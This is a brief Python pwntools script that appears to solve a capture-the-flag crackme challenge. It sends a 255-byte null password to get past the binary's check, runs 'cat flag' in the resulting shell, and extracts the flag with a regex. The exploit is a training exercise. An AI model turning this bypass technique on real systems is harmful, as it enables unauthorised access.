from pwn import *
import re

elf = ELF('./crackme2')
io = elf.process()

# BUFSIZE of 255
password = b"\x00" * 255

io.sendlineafter(b"Password:", password)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
